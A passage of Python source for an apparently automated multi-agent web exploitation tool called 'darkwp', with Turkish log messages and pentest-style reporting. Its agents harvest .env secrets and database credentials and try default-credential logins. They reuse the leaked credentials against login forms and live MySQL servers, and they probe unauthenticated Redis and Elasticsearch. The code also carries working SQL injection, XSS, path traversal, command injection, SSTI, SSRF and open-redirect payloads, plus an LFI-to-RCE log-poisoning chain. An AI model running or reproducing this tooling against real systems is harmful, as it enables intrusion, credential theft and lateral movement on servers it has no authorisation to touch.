                    res=fu.result()
                    if res: bus.add_candidate({"type":"file","url":res[1],"path":res[0],"score":8 if res[0] in HIGH_FILES else 5})
    def exploit(self,cand,bus,http):
        url=cand["url"]; p=cand.get("path",""); r=http.request(url,allow_redirects=False)
        if not r or r.status_code!=200: return False
        txt=r.text; snip=clean(txt)[:160]
        if "Index of /" in txt:
            bus.add_finding("Dizin listeleme: "+p,"Medium",url,"Index of /",snip,exploited=True,confidence="kesin",how="curl -sk "+url,category="Files"); return True
        if p.startswith("/.env"):
            sec=parse_env(txt); bus.data["secrets"].update(sec)
            inter={k:v for k,v in sec.items() if any(x in k.upper() for x in ("PASS","SECRET","KEY","TOKEN","DB","APP_"))}
            dbc={k:v for k,v in sec.items() if any(x in k.upper() for x in ("DB","MYSQL","USER","PASS"))}
            if dbc: bus.data["creds"].append({"source":"env","raw":dbc})
            bus.add_finding(".env sizintisi ("+p+")","Critical" if inter else "High",url,", ".join(list(sec.keys())[:10]),
                            ", ".join(f"{k}={v}" for k,v in list(inter.items())[:8]) or snip,exploited=True,confidence="kesin",how="curl -sk "+url,category="Secrets")
            if any(pt in (3306,5432,27017) for pt in bus.data["open_ports"]) and dbc:
                bus.add_finding("PIVOT: DB portu + .env","Critical",bus.target,"DB erisimi",exploited=True,confidence="kesin",how=".env + acik port",category="Pivot")
            return True
        if p in ("/.git/HEAD","/.git/config"):
            bus.add_finding("Git deposu ifsasi","High",url,"Kaynak kod",snip,exploited=True,confidence="kesin",how="curl -sk "+url,category="Secrets"); return True
        if "heapdump" in p:
            bus.add_finding("Actuator heapdump","Critical",url,"Bellek dokumu",snip,exploited=True,confidence="kesin",how="curl -sk "+url,category="Secrets"); return True
        if p.startswith("/actuator"):
            bus.add_finding("Actuator: "+p,"High",url,"HTTP 200",snip,exploited=True,confidence="kesin",how="curl -sk "+url,category="Secrets"); return True
        bus.add_finding("Hassas dosya/panel: "+p,"High" if p in HIGH_FILES else "Low",url,f"HTTP 200 ({len(txt)} b)",snip,exploited=True,confidence="kesin",
                        how="curl -sk "+url,category="Files"); return True

class WPAgent(Agent):
    name="WPAgent"
    def discover(self,bus,http):
        if "WordPress" not in bus.data.get("tech",[]): return
        bus.log(C.BOLD+"\n[A23] WPAgent"+C.W)
        r=http.request(urljoin(bus.target.split("?")[0].split("#")[0]+"/","wp-json/wp/v2/users"))
        if r and r.status_code==200:
            try:
                names=[u.get("slug") or u.get("name") for u in r.json()]
                if names: bus.add_finding("WP kullanici ifsasi","Low",bus.target,", ".join(map(str,names[:10])),exploited=True,how="wp-json/wp/v2/users",category="WP")
            except Exception: pass
        r=http.request(urljoin(bus.target.split("?")[0].split("#")[0]+"/","xmlrpc.php"))
        if r and r.status_code in (200,405): bus.add_finding("xmlrpc.php acik","Low",bus.target,"Brute riski",category="WP")

class GraphQLAgent(Agent):
    name="GraphQLAgent"; handles=["graphql"]
    Q='{"query":"{__schema{queryType{name} types{name}}}"}'
    def discover(self,bus,http):
        bus.log(C.BOLD+"\n[A*] GraphQLAgent"+C.W)
        for path in ("/graphql","/api/graphql","/v1/graphql","/query"):
            url=urljoin(bus.target.split("?")[0].split("#")[0]+"/",path.lstrip("/"))
            r=http.request(url,"POST",data=self.Q,headers={"Content-Type":"application/json"})
            if r and ("__schema" in r.text or "queryType" in r.text): bus.add_candidate({"type":"graphql","url":url,"score":8}); return
    def exploit(self,cand,bus,http):
        r=http.request(cand["url"],"POST",data=self.Q,headers={"Content-Type":"application/json"})
        if r and ("queryType" in r.text or "__schema" in r.text):
            types=re.findall(r'"name":"([A-Za-z0-9_]+)"',r.text); extra=""
            r2=http.request(cand["url"],"POST",data='{"query":"{ __typename darkwp_nonexistent_field }"}',headers={"Content-Type":"application/json"})
            if r2 and ("Did you mean" in r2.text or "suggestion" in r2.text.lower()): extra=" | field suggestion acik"
            bus.add_finding("GraphQL introspection acik","High",cand["url"],"Tipler: "+", ".join(types[:15])+extra,"introspection",exploited=True,confidence="kesin",
                            how="POST {__schema}",category="API"); return True
        return False

class MassAssignmentAgent(Agent):
    name="MassAssignmentAgent"; handles=["massassign"]
    EXTRA={"is_admin":"true","admin":"1","role":"admin","isAdmin":"true"}
    def discover(self,bus,http):
        posts=[p for p in bus.points if p["method"].upper()=="POST"][:5]
        if not posts: return
        bus.log(C.BOLD+"\n[A*] MassAssignmentAgent"+C.W)
        for p in posts:
            base=http.request(p["url"],"POST",data=dict(p["data"]))
            if not base: continue
            d=dict(p["data"]); d.update(self.EXTRA); r=http.request(p["url"],"POST",data=d)
            if r and r.status_code==base.status_code and abs(len(r.text)-len(base.text))>30 and not any(w in r.text.lower() for w in ("error","invalid","required")):
                bus.add_candidate({"type":"massassign","url":p["url"],"method":"POST","data":p["data"],"extra":self.EXTRA,"score":5}); return
    def exploit(self,cand,bus,http):
        base=http.request(cand["url"],"POST",data=dict(cand["data"]))
        d=dict(cand["data"]); d.update(cand["extra"]); r=http.request(cand["url"],"POST",data=d)
        if base and r and r.status_code==base.status_code and abs(len(r.text)-len(base.text))>30 and not any(w in r.text.lower() for w in ("error","invalid","required")):
            bus.add_finding("Mass Assignment (olasi)","Medium",cand["url"],"admin/role alanlari enjekte edildi","yanit degisti",
                            exploited=False,confidence="olası",how="POST + "+str(cand["extra"]),category="API"); return False
        return False

class PrototypeAgent(Agent):
    name="PrototypeAgent"; handles=["prototype"]
    def discover(self,bus,http):
        if not bus.browser or bus.browser.kind!="playwright":
            bus.log(C.BOLD+"\n[A*] PrototypeAgent: tarayici yok -> atlandi"+C.W); return
        bus.log(C.BOLD+"\n[A*] PrototypeAgent (client)"+C.W)
        url=bus.target+("&" if "?" in bus.target else "?")+"__proto__[dp]=1"
        if bus.browser.check_proto(url): bus.add_candidate({"type":"prototype","url":bus.target,"score":5})
    def exploit(self,cand,bus,http):
        url=bus.target+("&" if "?" in bus.target else "?")+"__proto__[dp]=1"
        if bus.browser and bus.browser.check_proto(url):
            bus.add_finding("Prototype Pollution (client)","Medium",cand["url"],"Object.prototype.dp set",exploited=True,confidence="kesin",
                            how="tarayici kontrolu",category="Client"); return True
        return False

class PlannerAgent(Agent):
    name="PlannerAgent"
    def followup(self,bus,http):
        hits=bus.data.get("lfi_hits",[])
        if not hits: return
        bus.log(C.BOLD+"\n[A*] PlannerAgent (LFI->config->cred)"+C.W)
        for h in hits[:2]:
            for cf in ("../../../../var/www/html/.env","../../../../var/www/.env","../../../../app/.env",
                       "../../../../var/www/html/wp-config.php","../../../../etc/nginx/nginx.conf"):
                r=inject(http,h["point"],h["param"],cf)
                if not r: continue
                sec=parse_env(r.text)
                if sec:
                    bus.data["secrets"].update(sec)
                    dbc={k:v for k,v in sec.items() if any(x in k.upper() for x in ("DB","USER","PASS","MYSQL"))}
                    if dbc:
                        bus.data["creds"].append({"source":"lfi","raw":dbc})
                        bus.add_finding("Planner: LFI->config->DB kimligi","Critical",h["point"]["url"],h["param"],
                                        ", ".join(list(sec.keys())[:8]),exploited=True,confidence="olası",
                                        how="LFI ile config okundu",category="Pivot"); return

class AuthAgent(Agent):
    name="AuthAgent"; handles=["auth"]
    def discover(self,bus,http):
        for lf in bus.login_forms: bus.add_candidate({"type":"auth","url":lf["url"],"form":lf,"score":7})
    def _try(self,bus,http,lf,u,p,blen):
        data=dict(lf["data"])
        if lf["user"]: data[lf["user"]]=u
        data[lf["pw"]]=p
        r=http.request(lf["url"],"GET",params=data) if lf["method"]=="GET" else http.request(lf["url"],"POST",data=data)
        if not r: return False
        body=r.text.lower()
        fail=["invalid","incorrect","wrong","failed","try again","not found","hatali","yanlis"]
        if any(w in body for w in fail) and not re.search(r"\b(logout|dashboard|welcome|hosgeldin|sign ?out|my account|profile)\b",body): return False
        if re.search(r"\b(logout|dashboard|welcome|hosgeldin|sign ?out|my account|profile)\b",body): return True
        lowurl=(r.url or "").lower()
        if any(x in lowurl for x in ("dashboard","account","profile","admin")) and "login" not in lowurl and "signin" not in lowurl: return True
        if blen>0 and r.cookies and abs(len(r.text)-blen)>40: return True
        return False
    def exploit(self,cand,bus,http):
        lf=cand["form"]; base=http.request(lf["url"]); blen=len(base.text) if base else 0
        for u,p in DEFAULT_CREDS:
            if self._try(bus,http,lf,u,p,blen):
                bus.data["authenticated"]=True
                bus.add_finding("Varsayilan giris","High",lf["url"],f"{u}:{p}","Login basarili",exploited=True,confidence="kesin",how=f"{u}:{p}",category="Auth"); return True
        return False
    def followup(self,bus,http):
        if not bus.login_forms: return
        if bus.data.get("authenticated"): return
        shared=[]
        for c in bus.data.get("creds",[]):
            raw=c.get("raw",{})
            u=next((raw[k] for k in raw if k.upper() in ("DB_USER","MYSQL_USER","DB_USERNAME","USER")),None)
            p=next((raw[k] for k in raw if k.upper() in ("DB_PASS","DB_PASSWORD","MYSQL_PASSWORD","PASS","PASSWORD")),None)
            if u and p: shared.append((u,p))
        if not shared: return
        bus.log(C.BOLD+"\n[A24] AuthAgent(followup)"+C.W)
        for lf in bus.login_forms[:3]:
            base=http.request(lf["url"]); blen=len(base.text) if base else 0
            for u,p in shared:
                if self._try(bus,http,lf,u,p,blen):
                    bus.data["authenticated"]=True
                    bus.add_finding("Paylasilan kimlikle giris (.env->login)","Critical",lf["url"],f"{u}:{p}","FileAgent->AuthAgent",exploited=True,confidence="kesin",
                                    how="ajanlar arasi",category="Pivot")
                    r=http.request(bus.target)
                    if r: parse_html(bus,bus.target,r.text); bus.log("  [auth] authenticated re-crawl")
                    return

class FallbackAgent(Agent):
    name="FallbackAgent"; handles=["sqli","cmdi","lfi","xss","redirect","ssrf","file","ssti","idor"]
    def exploit(self,cand,bus,http):
        t=cand["type"]
        try:
            if t=="sqli":
                point={"url":cand["url"],"method":cand["method"],"data":cand["data"]}
                for pl in ["'/**/OR/**/1=1-- -","\" OR \"1\"=\"1\"-- -","') OR ('1'='1'-- -","1 OR 1=1-- -"]:
                    r=inject(http,point,cand["param"],pl)
                    if r and is_sql_error(r.text):
                        bus.add_finding("SQLi (fallback)","High",cand["url"],f"param={cand['param']}","fallback payload",exploited=True,confidence="olası",how=bus.curl(point,cand["param"],pl),category="SQLi"); return True
                return False
            if t=="file":
                r=http.request(cand["url"],allow_redirects=False)
                if r and r.status_code==200 and len(r.text)>15:
                    bus.add_finding("Hassas dosya (fallback): "+cand.get("path",""),"Medium",cand["url"],"HTTP 200",clean(r.text)[:120],exploited=True,confidence="olası",how="curl -sk "+cand["url"],category="Files"); return True
                return False
            if t=="xss":
                point={"url":cand["url"],"method":cand["method"],"data":cand["data"]}; param=cand["param"]
                for pl in ['"><img src=x onerror=alert(1)>',"darkwpXSS<script>alert(1)</script>"]:
                    r=inject(http,point,param,pl)
                    if r and pl in r.text:
                        bus.add_finding("Reflected XSS (fallback)","Medium",cand["url"],f"param={param}","alt payload",exploited=True,confidence="olası",how=bus.curl(point,param,pl),category="XSS"); return True
                return False
            if t=="lfi":
                point={"url":cand["url"],"method":cand["method"],"data":cand["data"]}; param=cand["param"]
                for pl in ["..%2f..%2f..%2f..%2fetc%2fpasswd","/etc/passwd","....//....//etc/passwd"]:
                    r=inject(http,point,param,pl)
                    if r and "root:x:0:0:" in r.text:
                        bus.add_finding("LFI (fallback)","High",cand["url"],f"param={param}","alt traversal",exploited=True,confidence="olası",how=bus.curl(point,param,pl),category="LFI"); return True
                return False
            if t=="redirect":
                point={"url":cand["url"],"method":cand["method"],"data":cand["data"]}; param=cand["param"]
                for val in ["//evil.com","https://evil.com","http://evil.com"]:
                    data=dict(point["data"]); data[param]=val
                    r=http.request(point["url"],"GET",params=data,allow_redirects=False) if point["method"].upper()=="GET" else http.request(point["url"],"POST",data=data,allow_redirects=False)
                    if r and 300<=r.status_code<400 and "evil.com" in r.headers.get("location",""):
                        bus.add_finding("Open Redirect (fallback)","Medium",cand["url"],f"param={param}","alt payload",exploited=True,confidence="olası",how=bus.curl(point,param,val),category="Redirect"); return True
                return False
            if t=="ssrf":
                point={"url":cand["url"],"method":cand["method"],"data":cand["data"]}; param=cand["param"]
                for tgt in ["http://127.0.0.1/","http://169.254.169.254/","http://[::1]/"]:
                    r=inject(http,point,param,tgt)
                    if r and any(m in r.text for m in ("127.0.0.1","ami-id","localhost")):
                        bus.add_finding("SSRF (fallback)","High",cand["url"],f"param={param}","alt payload",exploited=True,confidence="olası",how=bus.curl(point,param,tgt),category="SSRF"); return True
                return False
            if t=="cmdi":
                point={"url":cand["url"],"method":cand["method"],"data":cand["data"]}; param=cand["param"]
                for pl in [";id;#","|id","$(id)"]:
                    r=inject(http,point,param,pl)
                    if r and re.search(r"uid=\d+\(",r.text):
                        bus.add_finding("Command Injection (fallback)","Critical",cand["url"],f"param={param}","alt payload",exploited=True,confidence="olası",how=bus.curl(point,param,pl),category="RCE"); return True
                return False
            if t=="ssti":
                point={"url":cand["url"],"method":cand["method"],"data":cand["data"]}; param=cand["param"]
                for pl in ["${{7186*2}}","{{7186*2}}","<%= 7186*2 %>"]:
                    r=inject(http,point,param,pl)
                    if r and "14372" in r.text:
                        bus.add_finding("SSTI (fallback)","High",cand["url"],f"param={param}","alt payload",exploited=True,confidence="olası",how=bus.curl(point,param,pl),category="SSTI"); return True
                return False
            if t=="idor":
                point={"url":cand["url"],"method":cand["method"],"data":cand["data"]}
                base=inject(http,point,cand["param"],cand["data"][cand["param"]]); alt=inject(http,point,cand["param"],cand["alt"])
                if base and alt and alt.status_code==200 and ratio(base.text,alt.text)<0.85:
                    bus.add_finding("IDOR (fallback)","Medium",cand["url"],f"param={cand['param']}","alt ID",exploited=True,confidence="olası",how=bus.curl(point,cand["param"],cand["alt"]),category="IDOR"); return True
                return False
        except Exception: pass
        return False

class OOBFollowupAgent(Agent):
    name="OOBFollowupAgent"
    def followup(self,bus,http):
        pend=bus.data.get("oob_pending",[])
        if not pend or not bus.oob: return
        bus.log(C.BOLD+"\n[A25] OOBFollowupAgent"+C.W)
        end=time.time()+8
        if bus.deadline: end=min(end, bus.deadline)
        while time.time()<end:
            if STOP_EVENT.is_set(): break
            if all(bus.oob.got(p["token"]) for p in pend): break
            for _ in range(4):
                if STOP_EVENT.is_set(): break
                time.sleep(0.5)
        resolved=[p for p in pend if bus.oob.got(p["token"])]
        for p in resolved:
            _lbl = p.get("label") or p["type"]
            if "(OOB)" not in _lbl: _lbl += " (OOB)"
            bus.add_finding(_lbl,"High",p["url"],"callback alindi",p["token"],
                            exploited=True,confidence="kesin",how=p.get("how","OOB"),category="OOB")
        bus.data["oob_pending"]=[p for p in pend if not bus.oob.got(p["token"])]

class ChainAgent(Agent):
    name="ChainAgent"
    def followup(self,bus,http):
        if not bus.data.get("open_ports"):
            bus.log("  [i] ChainAgent: acik port bilgisi yok (redis/es/mysql pivot atlandi)")
        try:
            if 6379 in bus.data.get("open_ports",[]):
                s=socket.socket(); s.settimeout(3); s.connect((bus.domain,6379)); s.sendall(b"PING\r\n"); d=s.recv(64); s.close()
                if b"PONG" in d:
                    bus.add_finding("Redis kimlik dogrulamasiz (unauth)","Critical",bus.domain,"6379 PING->PONG","RCE/veri erisimi",
                                    exploited=True,confidence="kesin",how="redis PING",category="PostExploit")
        except Exception: pass
        try:
            if 9200 in bus.data.get("open_ports",[]):
                r=http.request(f"http://{bus.domain}:9200/_cat/indices")
                if r and r.status_code==200 and len(r.text.strip())>0:
                    bus.add_finding("Elasticsearch acik (unauth)","High",bus.domain,"indeksler okunabilir",r.text[:120],
                                    exploited=True,confidence="kesin",how="GET _cat/indices",category="PostExploit")
        except Exception: pass
        try:
            dbc=None
            for c in bus.data.get("creds",[]):
                raw=c.get("raw",{})
                u=next((raw[k] for k in raw if k.upper() in ("DB_USER","MYSQL_USER","DB_USERNAME")),None)
                p=next((raw[k] for k in raw if k.upper() in ("DB_PASS","DB_PASSWORD","MYSQL_PASSWORD","PASS")),None)
                if u and p: dbc=(u,p); break
            if dbc and 3306 in bus.data.get("open_ports",[]):
                if ensure_pkg("pymysql",timeout=45):
                    import pymysql
                    conn=None
                    try:
                        conn=pymysql.connect(host=bus.domain,user=dbc[0],password=dbc[1],connect_timeout=5)
                        cur=conn.cursor(); cur.execute("SELECT VERSION()"); ver=cur.fetchone()
                        bus.add_finding("PIVOT: MySQL'e gercek baglanti","Critical",bus.domain,f"{dbc[0]}:{dbc[1]}","VERSION="+str(ver),
                                        exploited=True,confidence="kesin",how="pymysql baglanti",category="Pivot")
                    finally:
                        if conn is not None:
                            try: conn.close()
                            except Exception: pass
                else:
                    bus.log("  [!] pymysql kurulamadi -> MySQL pivot atlandi")
        except Exception as e: bus.log_error("mysql_pivot",e)
        try:
            hits=bus.data.get("lfi_hits",[])
            if hits:
                http.request(bus.target,headers={"User-Agent":"darkwpLOGPROOF"})
                for h in hits[:2]:
                    for logp in ("/var/log/nginx/access.log","/var/log/apache2/access.log","/var/log/httpd/access_log"):
                        r=inject(http,h["point"],h["param"],"../../../../.."+logp)
                        if r and "darkwpLOGPROOF" in r.text:
                            bus.add_finding("Log Poisoning (LFI->RCE yolu)","High",h["point"]["url"],h["param"],
                                            "User-Agent loga yaziliyor, LFI ile okunabiliyor",exploited=True,confidence="olası",
                                            how="User-Agent + LFI",category="LFI"); return
        except Exception: pass

class Supervisor:
    def __init__(self,bus,http):
        self.bus=bus; self.http=http; self.agents=[]; self.exploiters={}
    def register(self,agent):
        self.agents.append(agent)
        for t in agent.handles: self.exploiters.setdefault(t,[]).append(agent)
    def _early_auth(self):
        bus=self.bus; http=self.http
        bus.data["_early_auth_done"]=True
        if not bus.login_forms: return
        if bus.data.get("authenticated"): return
        auth=next((x for x in self.agents if getattr(x,"name","")=="AuthAgent"), None)
        if not auth: return
        bus.log(C.BOLD+"\n[>] ERKEN GIRIS (login-first)"+C.W)
        for lf in bus.login_forms[:3]:
            if bus.stopping(): break
            cand={"type":"auth","url":lf["url"],"form":lf,"score":7}
            try:
                if auth.exploit(cand,bus,http): break
            except Exception as e:
                bus.log_error("early_auth",e)
        if bus.data.get("authenticated"):
            bus.data["_auth_crawled"]=True
            bus.log("  [login-first] oturum acildi -> oturumlu yeniden crawl")
            for nm in ("CrawlAgent","JSAnalyzerAgent","OpenAPIAgent"):
                if bus.stopping(): break
                ag=next((x for x in self.agents if getattr(x,"name","")==nm),None)
                if ag:
                    try: ag.discover(bus,http)
                    except Exception as e: bus.log_error("auth_recrawl:"+nm,e)
        else:
            bus.log("  [login-first] varsayilan kimlikle giris olmadi -> normal akis")

    def discover(self):
        resume=getattr(self.bus,"resume_loaded",False)
        for a in self.agents:
            if STOP_EVENT.is_set(): break
            if type(a).discover is Agent.discover: continue
            if resume and a.name in self.bus.data["coverage"]["agents"]:
                self.bus.log(f"  [resume] {a.name} atlandi (onceki state)"); continue
            if self.bus.deadline and time.time()>self.bus.deadline and a.name in ("CrawlAgent","FileAgent","ToolAgent","OpenAPIAgent","SubdomainAgent","TakeoverAgent","JSAnalyzerAgent","BrowserCrawlerAgent","FlowAgent","WPAgent"):
                self.bus.log(f"  [~] sure butcesi doldu -> {a.name} atlandi"); continue
            if a.name=="AuthAgent" and self.bus.data.get("_early_auth_done") and self.bus.data.get("authenticated"):
                continue
            self.bus.data["coverage"]["agents"].add(a.name)
            self.bus.current_agent=a.name
            try:
                a.discover(self.bus,self.http)
                if a.name=="CrawlAgent" and not self.bus.data.get("_early_auth_done"):
                    self._early_auth()
            except Exception as e:
                self.bus.log_error(a.name,e)
                if isinstance(e,(requests.exceptions.ConnectionError,requests.exceptions.Timeout)):
                    saved=self.http.use_urllib; self.http.use_urllib=True
                    try: a.discover(self.bus,self.http)
                    except Exception as e2: self.bus.log_error(a.name,e2)
                    self.http.use_urllib=saved
    def exploit_all(self):
        self.bus.log(C.BOLD+"\n[>] SIZMA DONGUSU (Q-learning)"+C.W)
        cands=sorted(self.bus.candidates,key=lambda c:-(c.get("score",5)*self.bus.weight(c["type"])))
        self.bus.log(f"  Toplam {len(cands)} aday")
        _dl_logged=False
        for c in cands:
            if STOP_EVENT.is_set(): break
            if self.bus.deadline and time.time()>self.bus.deadline and not _dl_logged:
                _dl_logged=True; self.bus.log("  [~] sure butcesi doldu (sizma devam ediyor)")
            done=False
            _agents=self.exploiters.get(c["type"],[])
            if not _agents:
                self.bus.log(f"  {C.Y}[!]{C.W} {c['type']} icin exploiter yok -> atlandi")
                continue
            for agent in _agents:
                self.bus.current_agent=agent.name
                try:
                    if agent.exploit(c,self.bus,self.http): done=True; break
                except Exception as e:
                    self.bus.log_error(agent.name,e)
                    self.bus.log(f"  [DBG] {c['type']} exploit {agent.name} hata: {e}")

            self.bus.bump(c["type"],done); self.bus.qupdate(c["type"],1.0 if done else 0.0)
            if not done: self.bus.log(f"  {C.Y}[!]{C.W} {c['type']} @ {c.get('url')} sizilamadi -> sonraki")
    def followups(self):
        for a in self.agents:
            if STOP_EVENT.is_set(): break
            if type(a).followup is Agent.followup: continue
            self.bus.data["coverage"]["agents"].add(a.name)
            self.bus.current_agent=a.name
            try: a.followup(self.bus,self.http)
            except Exception as e: self.bus.log_error(a.name,e)
    def deep_escalation(self):
        if any(f["exploited"] for f in self.bus.findings): return
        self.bus.deep_ran=True
        self.bus.log(C.BOLD+"\n[>] DERIN TUR (escalation)"+C.W)
        cap=min(20,max(1,int(self.bus.max_points or 20)))
        for point in self.bus.points[:cap]:
            if STOP_EVENT.is_set(): break
            for m in ("PUT","DELETE","PATCH"):
                r=self.http.request(point["url"],m)
                if r and r.status_code in (200,201,204):
                    self.bus.add_finding(f"HTTP {m} izinli","Low",point["url"],"Yazma metodu acik","",exploited=False,category="Methods")
        tries=0
        for c in list(self.bus.candidates):
            if c["type"]=="sqli" and tries<30:
                tries+=1
                point={"url":c["url"],"method":c["method"],"data":c["data"]}
                for pl in ["%27","1%27%20OR%201=1--","' OR 1=1#"]:
                    r=inject(self.http,point,c["param"],pl)
                    if r and is_sql_error(r.text):
                        self.bus.add_finding("SQLi (deep/encoded)","High",c["url"],f"param={c['param']}","encoded payload",exploited=True,confidence="olası",
                                             how=self.bus.curl(point,c["param"],pl),category="SQLi"); break

def _to_jsonable(o):
    if isinstance(o,set): return list(o)
    if isinstance(o,dict): return {str(k): _to_jsonable(v) for k,v in o.items()}
    if isinstance(o,(list,tuple)): return [_to_jsonable(x) for x in o]
    return o

class DB:
    def __init__(self,path):
        self.conn=sqlite3.connect(path,check_same_thread=False); self.lock=threading.Lock()
        self.conn.execute("CREATE TABLE IF NOT EXISTS findings(id INTEGER PRIMARY KEY, target TEXT, name TEXT, severity TEXT, url TEXT, exploited INTEGER, how TEXT, first_seen TEXT, last_seen TEXT, UNIQUE(target,name,url))")
        self.conn.execute("CREATE TABLE IF NOT EXISTS state(target TEXT PRIMARY KEY, data TEXT)")
        self.conn.commit()
        _chmod_private(path)
    def known(self,target):
        with self.lock:
            cur=self.conn.execute("SELECT name,url FROM findings WHERE target=?",(target,)); return set((r[0],r[1]) for r in cur)
    def upsert(self,target,findings):
        now=str(datetime.datetime.now())
        with self.lock:
            for f in findings:
                cur=self.conn.execute("SELECT id FROM findings WHERE target=? AND name=? AND url=?",(target,f["name"],f["url"]))
                row=cur.fetchone()
                if row: self.conn.execute("UPDATE findings SET last_seen=?,severity=?,exploited=?,how=? WHERE id=?",(now,f["severity"],1 if f["exploited"] else 0,f["how"],row[0]))
                else: self.conn.execute("INSERT INTO findings(target,name,severity,url,exploited,how,first_seen,last_seen) VALUES(?,?,?,?,?,?,?,?)",(target,f["name"],f["severity"],f["url"],1 if f["exploited"] else 0,f["how"],now,now))
            self.conn.commit()
    def save_state(self,target,obj):
        obj=_to_jsonable(obj)
        with self.lock:
            self.conn.execute("INSERT INTO state(target,data) VALUES(?,?) ON CONFLICT(target) DO UPDATE SET data=excluded.data",(target,json.dumps(obj,default=str)))
            self.conn.commit()
    def load_state(self,target):
        with self.lock:
            cur=self.conn.execute("SELECT data FROM state WHERE target=?",(target,)); row=cur.fetchone()
            return json.loads(row[0]) if row else None

def save_stats(bus,path):
    try:
        with open(path,"w",encoding="utf-8") as f: json.dump(bus.data["stats"],f)
    except Exception: pass
def load_stats(bus,path):
    try:
        with open(path,encoding="utf-8") as f: bus.data["stats"]=json.load(f)
    except Exception: bus.data["stats"]={}

def sarif(bus,path):
    rules=[]; results=[]; seen=set()
    for f in bus.findings:
        rid=re.sub(r"\W+","_",f["name"])[:40]
        if rid not in seen: seen.add(rid); rules.append({"id":rid,"name":f["name"],"shortDescription":{"text":f["category"] or f["name"]}})
        results.append({"ruleId":rid,"level":{"Critical":"error","High":"error","Medium":"warning","Low":"note","Info":"note"}.get(f["severity"],"note"),
                        "message":{"text":f["name"]+" | "+(f["detail"] or "")+" | "+(f["how"] or "")},
                        "locations":[{"physicalLocation":{"artifactLocation":{"uri":f["url"]}}}]})
    with open(path,"w",encoding="utf-8") as fh:
        json.dump({"$schema":"https://json.schemastore.org/sarif-2.1.0.json","version":"2.1.0","runs":[{"tool":{"driver":{"name":"darkwp","rules":rules}},"results":results}]},fh,ensure_ascii=False,indent=2)

def notify(bus,risk,exp,cnt,newc):
    try:
        requests.post(bus.webhook,json={"target":bus.target,"risk":risk,"exploited":exp,"new":newc,"summary":cnt},timeout=10); bus.log("  [webhook] gonderildi")
    except Exception as e: bus.log_error("webhook",e)

def enrich_epss(bus):
    cves=set()
    for f in bus.findings:
        if f.get("epss"): continue
        for m in re.finditer(r"CVE-\d{4}-\d{3,7}",f["name"]+" "+f.get("detail","")+" "+f.get("evidence","")):
            cves.add(m.group(0))
    cves=list(cves)[:50]
    if not cves: return
    try:
        r=requests.get("https://api.first.org/data/v1/epss",params={"cve":",".join(cves)},timeout=10,verify=False)
        data={d["cve"]:d.get("epss") for d in r.json().get("data",[])}
        for f in bus.findings:
            if f.get("epss"): continue
            for m in re.finditer(r"CVE-\d{4}-\d{3,7}",f["name"]+" "+f.get("detail","")+" "+f.get("evidence","")):
                if m.group(0) in data: f["epss"]=data[m.group(0)]; break
    except Exception: pass

def llm_triage(bus):
    url=os.environ.get("DARKWP_LLM_URL")
    if not url: return None
    try:
        payload={"target":bus.target,"findings":[{"name":f["name"],"sev":f["severity"],"url":f["url"],"exploited":f["exploited"]} for f in bus.findings[:30]]}
        r=requests.post(url,json={"model":os.environ.get("DARKWP_LLM_MODEL","gpt-3.5-turbo"),
            "messages":[{"role":"user","content":"Bu pentest bulgularini Turkce 5 satirda triyaj et ve en kritik 3 aksiyonu yaz: "+json.dumps(payload,ensure_ascii=False)}]},timeout=6)
        j=r.json(); return j.get("choices",[{}])[0].get("message",{}).get("content") or j.get("text")
    except Exception: return None

def report(bus,db):
    bus.log(C.BOLD+"\n[>] RAPOR"+C.W)
    if getattr(bus,"epss",False): enrich_epss(bus)
    bus._findings_all=list(bus.findings)
    _mc=(getattr(bus,"min_confidence",None) or "").strip().lower()
    if _mc or getattr(bus,"hide_info",False):
        _order={"kesin":3,"olasi":2,"olası":2,"spekülatif":1,"spekulatif":1}
        _need=_order.get(_mc,0) if _mc else 0
        def _keep(f):
            if getattr(bus,"hide_info",False) and f.get("severity")=="Info": return False
            if _need and _order.get((f.get("confidence") or "").strip().lower(),0)<_need: return False
            return True
        bus.findings=[f for f in bus.findings if _keep(f)]
        bus.log("  [filtre] min_confidence=%s hide_info=%s -> %d bulgu" % (_mc or "-", getattr(bus,"hide_info",False), len(bus.findings)))
    ts=datetime.datetime.now().strftime("%Y%m%d_%H%M%S")+"_"+str(os.getpid()); host=bus.host.replace(":","_")
    md=f"rapor_{host}_{ts}.md"; jf=f"rapor_{host}_{ts}.json"; hf=f"rapor_{host}_{ts}.html"; sf=f"rapor_{host}_{ts}.sarif"
    cnt={}
    for f in bus.findings: cnt[f["severity"]]=cnt.get(f["severity"],0)+1
    risk=min(100,sum(SCORE.get(f["severity"],0) for f in bus.findings))
    exp=[f for f in bus.findings if f["exploited"]]
    ordered=sorted(bus.findings,key=lambda f:(-SCORE.get(f["severity"],0),-f.get("cvss",0)))
    exp_sorted=sorted(exp,key=lambda f:(-SCORE.get(f["severity"],0),-f.get("cvss",0)))
    newf=[f for f in bus.findings if (f["name"],f["url"]) not in bus.old_keys]
    newset=set((f["name"],f["url"]) for f in newf)
    params=set()
    for p in bus.points: params.update(p["data"].keys())
    try: ip=socket.gethostbyname(bus.domain)
    except Exception: ip="?"
    did=[f"Hedef {bus.target} tarandi (IP {ip}).",
         f"Teknoloji: {', '.join(bus.data['tech']) or 'bilinmiyor'} | WAF: {bus.data['waf'] or 'yok'}.",
         f"{len(bus.links)} link, {len(bus.points)} nokta kesfedildi, ilk {min(len(bus.points), bus.max_points)} test edildi (max_points={bus.max_points}), {len(params)} parametre.",
         f"{bus.req_count} istek, {len(bus.candidates)} aday.",
         f"{len(bus.data['coverage']['techniques'])} teknik: {', '.join(sorted(bus.data['coverage']['techniques'])) or '-'}.",
         f"{len(bus.data['coverage']['agents'])} ajan gorev aldi.",
         f"Acik portlar: {', '.join(map(str,bus.data['open_ports'])) or '-'} | Alt alan: {len(bus.data['subdomains'])}.",
         f"Derin tur: {'EVET' if bus.deep_ran else 'Hayir'} | Sonuc: {len(bus.findings)} bulgu, {len(exp)} sizma, {len(newf)} YENI."]
    triage=llm_triage(bus)
    try: db.upsert(bus.target, getattr(bus,"_findings_all",bus.findings))
    except Exception as e: bus.log_error("db_upsert",e)
    with open(md,"w",encoding="utf-8") as fh:
        fh.write(f"# Pentest Raporu — {bus.target}\n\n- Tarih: {datetime.datetime.now()}\n- **Risk Skoru: {risk}/100**\n\n## NE YAPTIM\n\n")
        for d in did: fh.write(f"- {d}\n")
        if triage: fh.write("\n## AI Triyaj\n\n"+triage+"\n")
        fh.write("\n## Ozet\n\n")
        for s in ("Critical","High","Medium","Low","Info"): fh.write(f"- **{s}**: {cnt.get(s,0)}\n")
